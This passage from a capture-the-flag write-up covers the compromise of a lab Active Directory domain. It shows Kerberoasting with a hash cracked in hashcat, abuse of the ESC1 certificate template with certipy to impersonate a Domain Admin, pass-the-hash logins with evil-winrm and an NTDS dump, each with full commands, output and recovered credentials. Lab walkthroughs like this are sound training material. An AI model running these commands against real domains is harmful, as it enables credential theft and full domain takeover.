990817d671a5f66c3c40fc5111637d4e6c4f24d1bd3e67a656e95dbc6eecd04c7c6926a337eaa8c4c35a0cb0c6140c9fdd29fd78819c48be2d30f79492af3bc07a443283a4e37325f49cdab6dcbf9c7e98ef84cd44a939033ac05a234daf9946ef13482634b2bb9140c7b25c3170f77cd7c6f7b6fea1ae7f27328b328474d0b57d5af1f86ea75e78d648185c8276e4d36b18b435fd86a369e33725dd7324beaf04196ad5b164d83c4f8de39fb7b919474d46cb1f022dd351cdc725ed5ccc73f72efe8b5f85a9bc11491b673749c5c6989e1718e1b02564611e1d202ecb513de51bb3fd594697987f1614c2257d64aabeec3251bdc142505816890658c7eea83abcfd467f71ed9d249b2abe4e0aeef433d14f37f15aeebb80b9affefbdeb81d14ff8e2f29444ed1c8b4e06f8ed47dc796ba7e4114c32e6500525e722f46473c08c7421f9ed1525d7967215ed5edf66cfdf4960f47559be84782cefe5bd4ff98e589a960888ea7dd1aa276b71fc293d5ccd1b404c1db74153cc2ac7d14042b3b9fa2f5ef0fe1b5d7f367e32ceb3ddfbfa9881f9695caac6fb28e372ac6ac7a9effec53b57ebca7d5d797146ea9b2ba10196dbbf04dee7a75fe069f35519ad05e5d55a4d5792e04a6ceeedc204345d370d8c3701d2cd586886b70b93288a6f42505ef6d9bd076eb1121685d223f470f60560f7bc7a0eaa1ca5c2b0b6ea646be88c011530de0dd65407e219e03050f962cd1a213497054b51
[VERBOSE] SPN added successfully for (Soulkiller.svc)
[+] Printing hash for (Soulkiller.svc)
$krb5tgs$23$*Soulkiller.svc$HACKSMARTER.LOCAL$hacksmarter.local/Soulkiller.svc*$2786e1027f3a5527076d53abab79f748$015c81260fbf578017ce2a30f2321cb08371d4ea7bf720866443abefb8a1066546cbf9e9dd9decaa079d2cf34d05acfcfdf3c91c36c5d1ca7e101823621410e2b5ec43fa277fb28de917a044c9e21af10ccf45c53b7910fa366f359c4cae88190c22e23a372465210b15208e3adb13ae798d4f20608ae79d6ff06fc467ab7f86441bb1ac34288553ef8cf7bd2ff82c57544bcaf07e8c544eb6d8c3061e0489239b03df09c176db94407334f958f6228ee3b1eb468de047d3efc68dc0b7907fa4e54783c38ad24a14b9d0681f9174fdbda1d71d8fedc2e729b01fecd8a9f9dc592bad3660f9be261e655ed2373d2be995a6e9cac70cef825022e66a84627e736d3b8f3b77ae2e0672a85bd591e2abbbe56cdcc97d66c5acee24c6a7b14fc3ef0a52237739c352a216ccfd1310644e9d9301b1c9ea0e1395e9b88cc1cee51f6088bab350d2d061b9709f4a759c568a319ea10c371339dec5a7899d5a6e9123a3900470e2d0b937cb68252f67ef3eb780fef5a13e0689a8c064acc50f559289aa572bab6cd940adcb3cf3be3fb37a7abce4fbc1205b3d01b9d1642033820578feb0aa9f5c1b5b9c77cbe6243d1d0a0a7ab5f303fa8ac015ee0004a4d36ff90c67ae26f810eae45173603bccc80ddda0ede82c4876c2ac75b3329d3cfb73ef4caff585adab2d23ea0313cb1700fdd3c39183f94918d8bfc010d39c401dee132af81e5a55785616512e858a1918212d2910cda2defb0867cda3fad1213c939a8156c28c18d0859cabcc9f7f9d4ea529a29470d5601f98133bbaf1fb9b8a74d33437be6ae89853261bc3354fce8c1fe029471e33ce89ad1e440425904d74fca22c11dfcd942a9acf0867424903333e4bacbd41c37d8e1c248aa69b6b7060505b46f72b977a5fe8137be45e67b7244d68c1db2d475983facd5febc1084ffd06bd1214854b2957d3a6f65022170635d6475c014e1b1d0cb2cad7625b6ce9d2e88222d093b4504596beecc5338d169d71f79f5cad0178b1af755d1cb142f6206f178c7f08449e5c5e547f74b7c9fa5d055b7efec7287aa63a96fab7d32bf9ee6f9a4246eb9be54faba3dee3e418db8354f78a4b91f4bd08dec4233da68ca64fa32e74b4ae7b60ab05a8d4911a98f33ffd585771ce4ed22f57f07846cafe13d64c26d55986b462124cbef377a6b1e1847792f57eb79c4aae5484bcbb7c7de5b63a7fcf876d7588650173f90aea6abf2384beef55878bc50247e403043bc1b649ac958ad247fdabbe4add82b890e51db9026e6712ce9e80a1a2759df90e05f66c4a37a0387219d93ccfef4b1c3b053f49b0ebbea18589ec8dfa56c95b773ca2bd3432ca98f6b85858aee8bbed04af31c064d0c20cf139d2385efa55af79d8f4aee00a18ec70758fae27e57a53b2226bf73da09a7cec70c98a2c958b57300d348ced3a6b6f041f0e0ce855786b5b4689a54e755873329e5052230569973dbb9dc695a9a37eb64039894e0159521be500253a7f1f5280a0b9a2c39dc6e13c960b409481c146bef72383010cb340a3a9c13be033a7b3868901
[VERBOSE] SPN removed successfully for (Soulkiller.svc)
```

the same cracking hash steps as before , go to john and crack the hash saved in a file.\
After that we will get

```bash
┌──(k㉿kali)-[~/Downloads/targetedKerberoast-main]
└─ nano soulkiller.txt

┌──(k㉿kali)-[~/Downloads/targetedKerberoast-main]
└─ hashcat soulkiller.txt /usr/share/wordlists/rockyou.txt
hashcat (v7.1.2) starting in autodetect mode

cuInit(): no CUDA-capable device is detected

OpenCL API (OpenCL 3.0 PoCL 6.0+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 18.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
====================================================================================================================================================
* Device #01: cpu-haswell-12th Gen Intel(R) Core(TM) i5-12450H, 6823/13647 MB (2048 MB allocatable), 12MCU

Hash-mode was not specified with -m. Attempting to auto-detect hash mode.
The following mode was auto-detected as the only one matching your input hash:

13100 | Kerberos 5, etype 23, TGS-REP | Network Protocol

NOTE: Auto-detect is best effort. The correct hash-mode is NOT guaranteed!
Do NOT report auto-detect issues unless you are certain of the hash type.

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 256

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
Rules: 1

Optimizers applied:
* Zero-Byte
* Not-Iterated
* Single-Hash
* Single-Salt

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Temperature abort trigger set to 90c

Host memory allocated for this attack: 515 MB (9068 MB free)

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

$krb5tgs$23$*Soulkiller.svc$HACKSMARTER.LOCAL$hacksmarter.local/Soulkiller.svc*$2786e1027f3a5527076d53abab79f748$015c81260fbf578017ce2a30f2321cb08371d4ea7bf720866443abefb8a1066546cbf9e9dd9decaa079d2cf34d05acfcfdf3c91c36c5d1ca7e101823621410e2b5ec43fa277fb28de917a044c9e21af10ccf45c53b7910fa366f359c4cae88190c22e23a372465210b15208e3adb13ae798d4f20608ae79d6ff06fc467ab7f86441bb1ac34288553ef8cf7bd2ff82c57544bcaf07e8c544eb6d8c3061e0489239b03df09c176db94407334f958f6228ee3b1eb468de047d3efc68dc0b7907fa4e54783c38ad24a14b9d0681f9174fdbda1d71d8fedc2e729b01fecd8a9f9dc592bad3660f9be261e655ed2373d2be995a6e9cac70cef825022e66a84627e736d3b8f3b77ae2e0672a85bd591e2abbbe56cdcc97d66c5acee24c6a7b14fc3ef0a52237739c352a216ccfd1310644e9d9301b1c9ea0e1395e9b88cc1cee51f6088bab350d2d061b9709f4a759c568a319ea10c371339dec5a7899d5a6e9123a3900470e2d0b937cb68252f67ef3eb780fef5a13e0689a8c064acc50f559289aa572bab6cd940adcb3cf3be3fb37a7abce4fbc1205b3d01b9d1642033820578feb0aa9f5c1b5b9c77cbe6243d1d0a0a7ab5f303fa8ac015ee0004a4d36ff90c67ae26f810eae45173603bccc80ddda0ede82c4876c2ac75b3329d3cfb73ef4caff585adab2d23ea0313cb1700fdd3c39183f94918d8bfc010d39c401dee132af81e5a55785616512e858a1918212d2910cda2defb0867cda3fad1213c939a8156c28c18d0859cabcc9f7f9d4ea529a29470d5601f98133bbaf1fb9b8a74d33437be6ae89853261bc3354fce8c1fe029471e33ce89ad1e440425904d74fca22c11dfcd942a9acf0867424903333e4bacbd41c37d8e1c248aa69b6b7060505b46f72b977a5fe8137be45e67b7244d68c1db2d475983facd5febc1084ffd06bd1214854b2957d3a6f65022170635d6475c014e1b1d0cb2cad7625b6ce9d2e88222d093b4504596beecc5338d169d71f79f5cad0178b1af755d1cb142f6206f178c7f08449e5c5e547f74b7c9fa5d055b7efec7287aa63a96fab7d32bf9ee6f9a4246eb9be54faba3dee3e418db8354f78a4b91f4bd08dec4233da68ca64fa32e74b4ae7b60ab05a8d4911a98f33ffd585771ce4ed22f57f07846cafe13d64c26d55986b462124cbef377a6b1e1847792f57eb79c4aae5484bcbb7c7de5b63a7fcf876d7588650173f90aea6abf2384beef55878bc50247e403043bc1b649ac958ad247fdabbe4add82b890e51db9026e6712ce9e80a1a2759df90e05f66c4a37a0387219d93ccfef4b1c3b053f49b0ebbea18589ec8dfa56c95b773ca2bd3432ca98f6b85858aee8bbed04af31c064d0c20cf139d2385efa55af79d8f4aee00a18ec70758fae27e57a53b2226bf73da09a7cec70c98a2c958b57300d348ced3a6b6f041f0e0ce855786b5b4689a54e755873329e5052230569973dbb9dc695a9a37eb64039894e0159521be500253a7f1f5280a0b9a2c39dc6e13c960b409481c146bef72383010cb340a3a9c13be033a7b3868901:MYpassword123#

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
Hash.Target......: $krb5tgs$23$*Soulkiller.svc$HACKSMARTER.LOCAL$hacks...868901
Time.Started.....: Thu Dec  3 12:04:53 2026 (2 secs)
Time.Estimated...: Thu Dec  3 12:04:55 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:  4970.3 kH/s (1.68ms) @ Accel:1024 Loops:1 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 10850304/14344385 (75.64%)
Rejected.........: 0/10850304 (0.00%)
Restore.Point....: 10838016/14344385 (75.56%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#01...: March329 -> MUHARRAM
Hardware.Mon.#01.: Temp: 74c Util: 70%

Started: Thu Dec  3 12:04:52 2026
Stopped: Thu Dec  3 12:04:57 2026
```

we verify it and it works :

```bash
┌──(k㉿kali)-[~/Downloads/targetedKerberoast-main]
└─ netexec smb hacksmarter.local -u 'soulkiller.svc' -p 'MYpassword123#' --shares
SMB         10.1.141.54     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hacksmarter.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.141.54     445    DC01             [+] hacksmarter.local\soulkiller.svc:MYpassword123#
SMB         10.1.141.54     445    DC01             [*] Enumerated shares
SMB         10.1.141.54     445    DC01             Share           Permissions     Remark
SMB         10.1.141.54     445    DC01             -----           -----------     ------
SMB         10.1.141.54     445    DC01             ADMIN$                          Remote Admin
SMB         10.1.141.54     445    DC01             C$                              Default share
SMB         10.1.141.54     445    DC01             IPC$            READ            Remote IPC
SMB         10.1.141.54     445    DC01             NETLOGON        READ            Logon server share
SMB         10.1.141.54     445    DC01             SYSVOL          READ            Logon server share

┌──(k㉿kali)-[~/Downloads/targetedKerberoast-main]
└─
```

on bloodhound we see that soulkiller is a member of Certificate Servce DCOM Access. We now know that AD CS is deployed here.\
![](/images/blog-ul-meu/static/Pasted%20image%2020261203120907.png)\
we can now use certipy-ad to enumerate the certificated authority and check for vulnerable templates :

```bash
┌──(k㉿kali)-[~/Downloads/targetedKerberoast-main]
└─ certipy-ad find -u 'soulkiller.svc' -p 'MYpassword123#' -dc-ip $IP -vulnerable -stdout
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 34 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 12 enabled certificate templates
[*] Finding issuance policies
[*] Found 14 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'hacksmarter-DC01-CA' via RRP
[!] Failed to connect to remote registry. Service should be starting now. Trying again...
[*] Successfully retrieved CA configuration for 'hacksmarter-DC01-CA'
[*] Checking web enrollment for CA 'hacksmarter-DC01-CA' @ 'DC01.hacksmarter.local'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : hacksmarter-DC01-CA
    DNS Name                            : DC01.hacksmarter.local
    Certificate Subject                 : CN=hacksmarter-DC01-CA, DC=hacksmarter, DC=local
    Certificate Serial Number           : 1DBC9F9ECF287FB04FDE66106578611F
    Certificate Validity Start          : 2025-09-21 15:32:14+00:00
    Certificate Validity End            : 2030-09-21 15:42:14+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : HACKSMARTER.LOCAL\Administrators
      Access Rights
        ManageCa                        : HACKSMARTER.LOCAL\Administrators
                                          HACKSMARTER.LOCAL\Domain Admins
                                          HACKSMARTER.LOCAL\Enterprise Admins
        ManageCertificates              : HACKSMARTER.LOCAL\Administrators
                                          HACKSMARTER.LOCAL\Domain Admins
                                          HACKSMARTER.LOCAL\Enterprise Admins
        Enroll                          : HACKSMARTER.LOCAL\Authenticated Users
Certificate Templates
  0
    Template Name                       : AI_Takeover
    Display Name                        : AI_Takeover
    Certificate Authorities             : hacksmarter-DC01-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : True
    Certificate Name Flag               : EnrolleeSuppliesSubject
    Enrollment Flag                     : IncludeSymmetricAlgorithms
                                          PublishToDs
    Private Key Flag                    : ExportableKey
    Extended Key Usage                  : Client Authentication
                                          Secure Email
                                          Encrypting File System
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 2
    Validity Period                     : 1 year
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2025-09-21T16:16:36+00:00
    Template Last Modified              : 2025-09-21T16:16:36+00:00
    Permissions
      Enrollment Permissions
        Enrollment Rights               : HACKSMARTER.LOCAL\Soulkiller.svc
                                          HACKSMARTER.LOCAL\Domain Admins
                                          HACKSMARTER.LOCAL\Enterprise Admins
      Object Control Permissions
        Owner                           : HACKSMARTER.LOCAL\Administrator
        Full Control Principals         : HACKSMARTER.LOCAL\Domain Admins
                                          HACKSMARTER.LOCAL\Enterprise Admins
        Write Owner Principals          : HACKSMARTER.LOCAL\Domain Admins
                                          HACKSMARTER.LOCAL\Enterprise Admins
        Write Dacl Principals           : HACKSMARTER.LOCAL\Domain Admins
                                          HACKSMARTER.LOCAL\Enterprise Admins
        Write Property Enroll           : HACKSMARTER.LOCAL\Domain Admins
                                          HACKSMARTER.LOCAL\Enterprise Admins
    [+] User Enrollable Principals      : HACKSMARTER.LOCAL\Soulkiller.svc
    [!] Vulnerabilities
      ESC1                              : Enrollee supplies subject and template allows client authentication.
    
```

cretipy flags esc1 on AI\_takeover.

[ESC1](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation) is a template misconfiguration , basically we can request a certificate naming any UPN, including a domain admin, and the CA issues it without manager approval.We then authenticate as that user via PKINIT, the Kerberos extension that lets a certificate stand in for a password.

We can now request a certificare as Administrator.taking the SID (security identifier) off the Administrator object in BloodHound under the Object Information tab.

```bash
┌──(k㉿kali)-[~/Downloads/targetedKerberoast-main]
└─ certipy-ad req -u 'soulkiller.svc' -p 'MYpassword123#' -dc-ip $IP -target 'dc01.hacksmarter.local' -ca 'hacksmarter-DC01-CA' -template 'AI_Takeover' -upn 'administrator@hacksmarter.local' -sid 'S-1-5-21-3154413470-3340737026-2748725799-500'
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 4
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@hacksmarter.local'
[*] Certificate object SID is 'S-1-5-21-3154413470-3340737026-2748725799-500'
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

if we try to use that cert we get an error

```bash
┌──(k㉿kali)-[~/Downloads/targetedKerberoast-main]
└─ certipy-ad auth -pfx 'administrator.pfx' -dc-ip $IP
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@hacksmarter.local'
[*]     SAN URL SID: 'S-1-5-21-3154413470-3340737026-2748725799-500'
[*]     Security Extension SID: 'S-1-5-21-3154413470-3340737026-2748725799-500'
[*] Using principal: 'administrator@hacksmarter.local'
[*] Trying to get TGT...
[-] Got error while trying to request TGT: Kerberos SessionError: KDC_ERR_KEY_EXPIRED(Password has expired; change password to reset)
[-] Use -debug to print a stacktrace
[-] See the wiki for more information
```

it is blocked by an expired password.\
![](/images/blog-ul-meu/static/Pasted%20image%2020261203122012.png)\
we can go back to bloodhound and examine the domain admins group to look for another target, we can try using the emperor here\
run

```bash
certipy-ad req -u 'soulkiller.svc' -p 'MYpassword123#' -dc-ip $IP -target 'dc01.hacksmarter.local' -ca 'hacksmarter-DC01-CA' -template 'AI_Takeover' -upn 'the_emperor@hacksmarter.local' -sid 'S-1-5-21-3154413470-3340737026-2748725799-1601'
```

it will return

```bash
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 5
[*] Successfully requested certificate
[*] Got certificate with UPN 'the_emperor@hacksmarter.local'
[*] Certificate object SID is 'S-1-5-21-3154413470-3340737026-2748725799-1601'
[*] Saving certificate and private key to 'the_emperor.pfx'
[*] Wrote certificate and private key to 'the_emperor.pfx'
```

we may now pull the hash

```bash
┌──(k㉿kali)-[~/Downloads/targetedKerberoast-main]
└─ certipy-ad auth -pfx 'the_emperor.pfx' -dc-ip $IP
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'the_emperor@hacksmarter.local'
[*]     SAN URL SID: 'S-1-5-21-3154413470-3340737026-2748725799-1601'
[*]     Security Extension SID: 'S-1-5-21-3154413470-3340737026-2748725799-1601'
[*] Using principal: 'the_emperor@hacksmarter.local'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'the_emperor.ccache'
[*] Wrote credential cache to 'the_emperor.ccache'
[*] Trying to retrieve NT hash for 'the_emperor'
[*] Got hash for 'the_emperor@hacksmarter.local': aad3b435b51404eeaad3b435b51404ee:d87640b0d83dc7f90f5f30bd6789b133
```

we can log in now as the emperor

```bash
┌──(k㉿kali)-[~/Downloads/targetedKerberoast-main]
└─ evil-winrm -i $IP -u 'the_emperor' -H 'd87640b0d83dc7f90f5f30bd6789b133'

Evil-WinRM shell v3.9

Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\the_emperor\Documents> dir
*Evil-WinRM* PS C:\Users\the_emperor\Documents>
```

we can now use netexec to dump the smb for administrator

```bash
┌──(k㉿kali)-[~/Downloads/targetedKerberoast-main]
└─ nxc smb $IP -u 'the_emperor' -H 'd87640b0d83dc7f90f5f30bd6789b133' --ntds --user Administrator
SMB         10.1.141.54     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hacksmarter.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.141.54     445    DC01             [+] hacksmarter.local\the_emperor:d87640b0d83dc7f90f5f30bd6789b133 (Pwn3d!)
SMB         10.1.141.54     445    DC01             [+] Dumping the NTDS, this could take a while so go grab a redbull...
SMB         10.1.141.54     445    DC01             Administrator:500:aad3b435b51404eeaad3b435b51404ee:4366ec0f86e29be2a4a5e87a1ba922ec:::
SMB         10.1.141.54     445    DC01             [+] Dumped 1 NTDS hashes to /home/k/.nxc/logs/ntds/DC01_10.1.141.54_2026-12-03_122639.ntds of which 1 were added to the database
SMB         10.1.141.54     445    DC01             [*] To extract only enabled accounts from the output file, run the following command:
SMB         10.1.141.54     445    DC01             [*] grep -iv disabled /home/k/.nxc/logs/ntds/DC01_10.1.141.54_2026-12-03_122639.ntds | cut -d ':' -f1
```

after we got the hash we can log in as damin and get the flag

```bash
┌──(k㉿kali)-[~/Downloads/targetedKerberoast-main]
└─ evil-winrm -i $IP -u 'Administrator' -H '4366ec0f86e29be2a4a5e87a1ba922ec'

Evil-WinRM shell v3.9

Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\Administrator\Documents> dir
*Evil-WinRM* PS C:\Users\Administrator\Documents> ls
*Evil-WinRM* PS C:\Users\Administrator\Documents> cd ..
*Evil-WinRM* PS C:\Users\Administrator> cd Desktop
*Evil-WinRM* PS C:\Users\Administrator\Desktop> dir


    Directory: C:\Users\Administrator\Desktop


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         6/21/2016   3:36 PM            527 EC2 Feedback.website
-a----         6/21/2016   3:36 PM            554 EC2 Microsoft Windows Guide.website
-a----         9/21/2025   3:31 PM             32 root.txt


*Evil-WinRM* PS C:\Users\Administrator\Desktop> cat root.txt
[REDACTED]
*Evil-WinRM* PS C:\Users\Administrator\Desktop>
```

done
